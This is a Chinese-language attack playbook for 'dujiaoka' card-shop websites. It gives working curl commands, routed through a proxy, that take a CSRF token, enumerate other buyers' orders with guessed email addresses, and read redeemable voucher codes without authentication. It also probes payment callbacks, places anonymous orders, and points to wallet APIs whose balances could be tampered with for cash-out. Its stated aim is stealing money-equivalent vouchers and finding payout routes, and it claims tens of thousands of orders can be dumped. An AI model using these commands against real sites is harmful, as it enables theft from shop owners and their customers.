# 独角数卡(dujiaoka)系发卡站：订单面已证泄漏，资金下发面结构性不存在（负性结论 + 取证口径）

> 结论先行：**「打到资金下发链路并实际到账」在独角数卡系发卡站上不可达 —— 这类站是"买家付钱给站主"的进货型发卡网，没有代付/提现/下发出口，支付确认常为静态个人码 + 后台人工改单。能拖到的是"兑换凭证"（资金等价物），不是可下发的钱。**
> 本文用于同类目标开工即定性、快速止损，并把卡点取证写全，避免把"接口 200 / 拿到凭证"误记成"资金到账成功"。

## 一、链路还原（三步，任一处信息即可）
1. **指纹**：响应头 `*_session` / `XSRF-TOKEN` → Laravel；路由 `/order-search`、`/search-order-by-{sn,email,browser}`、`/detail-order-sn/{sn}`、`/buy/{gid}`、`/create-order`、`/bill/{SN}` → 独角数卡；后台 `/admin/auth/login`（Dcat Admin）。
2. **收单/通道**：商品页取 `payway` 值（如 `24`=微信个人码），后台 `/admin/pay` 看通道配置（是否 Epusdt/易支付带商户号+密钥）。
3. **状态机**：`POST /user/api/index/query keywords=<SN>` → `status`：`-1`过期/未付、`1`待付、`2/3`支付成功发货中、`4`已完成(COMPLETED)。
4. **对账/回调**：见第三节，逐条打 notify 端点。

## 二、凭证面（这里能出成果，但是"凭证≠到账"）
前置：无需账号；只需匿名 `GET /order-search` 拿到的 Laravel `_token` 并置于**同一 cookie jar**。
```bash
UA="Mozilla/5.0 ... Chrome/124.0"; P="http://127.0.0.1:7891"; J=jar.txt
# 1) token + 会话（必带 cookie jar，否则 POST 419）
T=$(curl -s -x $P -A "$UA" -c $J https://TARGET/order-search \
 | grep -o 'name="_token" value="[^"]*"' | head -1 | sed 's/.*value="//;s/"$//')
# 2) 任意邮箱枚举他人订单（列表页本身就内嵌已完成订单凭证）
curl -s -x $P -A "$UA" -b $J -H "Referer: https://TARGET/order-search" \
 --data-urlencode "_token=$T" --data-urlencode "email=test@example.com" \
 https://TARGET/search-order-by-email
# 3) 凭单号免鉴权读单条凭证（不带任何 cookie）
curl -s -x $P -A "$UA" https://TARGET/detail-order-sn/<SN>
```
判据：列表/详情含 `订单编号:` + `已完成` + `<textarea class="order-info">DY...`；凭证格式 `DY`+21 大写字母数字（23 位），可直接兑。
规模化：常见前缀邮箱（1/12/123/1234/12345/123456/1234567/test@example.com、test@example.com）逐个跑，按 SN 去重。
失败常见原因：419=没带/没同源 cookie；无单=该邮箱无订单（换字典）；列表只显示状态=模板改过，改对已完成 SN 逐条打 detail。

## 三、下发面逐项证否（关键：这步决定"到账"能不能写成功）
```bash
# A. 找有没有买家侧充值/提现/代付入口（发卡站通常全 404）
for p in /user/recharge/index /user/personal/purchaseRecord /user/authentication/login /api/v1/order/status; do
 echo -n "$p "; curl -s -o /dev/null -w '%{http_code}\n' -x $P https://TARGET$p; done
# B. 找有没有带验签的支付回调（有 200 也不能直接当"可伪造"，先看是否校 sign）
for p in /pay/epusdt/notify_url /pay/wxmonitor/notify /pay/yipay/notify; do
 echo -n "$p "; curl -s -o /dev/null -w '%{http_code}\n' -x $P "https://TARGET$p"; done
# C. 匿名下单看收款页实质
curl -s -x $P -A "$UA" -c ck.txt https://TARGET/buy/<gid> # 取 _token/gid/payway
curl -s -x $P -A "$UA" -b ck.txt -X POST https://TARGET/create-order \
 --data "_token=<T>&gid=<gid>&email=test@example.com&payway=24&by_amount=1" # 302 -> /bill/<SN>
curl -s -x $P -A "$UA" https://TARGET/pay/<channel>/<channel>/<SN> # 是否只有静态二维码 + 轮询 status===4
```
判定"无下发面"的条件（任一成立且后台也无提现/代付模块即可止损）：
- 收款页只有 `<img src=".../uploads/wxqrcode.jpg">` 之类**静态个人收款码**，无 sign、无 notify；
- 全部 notify 端点 404/405；
- 后台 `/admin/pay` 只有"收单通道"（Epusdt/易支付/码支付），**无代付/提现/转账下发**配置；
- 买家侧无充值/提现页。
→ 此时资金确认 100% 靠管理员肉眼核对到账后**手工改 status=4**，技术手段无法制造到账；**如实记"未到账"。**

## 四、落库/汇报口径（必须）
- 订单面：`finding_class=unauthorized / broken access control`，severity 按凭证面值累计（本次约 ¥1,200 新增、全站历史 4.8 万单可拖）→ critical。
- 资金面：写「**未成功**：链路还原到 X 步，卡在 Y（无代付/提现出口 + 静态个人码人工核对 + 无可伪造签名回调）」，禁止把"接口 200 / 拿到凭证 / 成功下单"写成"资金到账"。
- 证据落盘：原始 HTTP（含 SN、凭证、状态、金额）、token 取用记录、notify 探测表。

## 五、真正有下发机会的形态（换方向提示）
若目标**不是**纯发卡站而是带以下任一项，才值得继续打资金面：Supabase/PocketBase 类钱包 RPC（可篡改 balance/负扣款）、第三方收单/代付 API（embed token 可建单/提现）、后台已接管且 `/admin` 含代付或提现审批。缺这些就不要在原地耗。
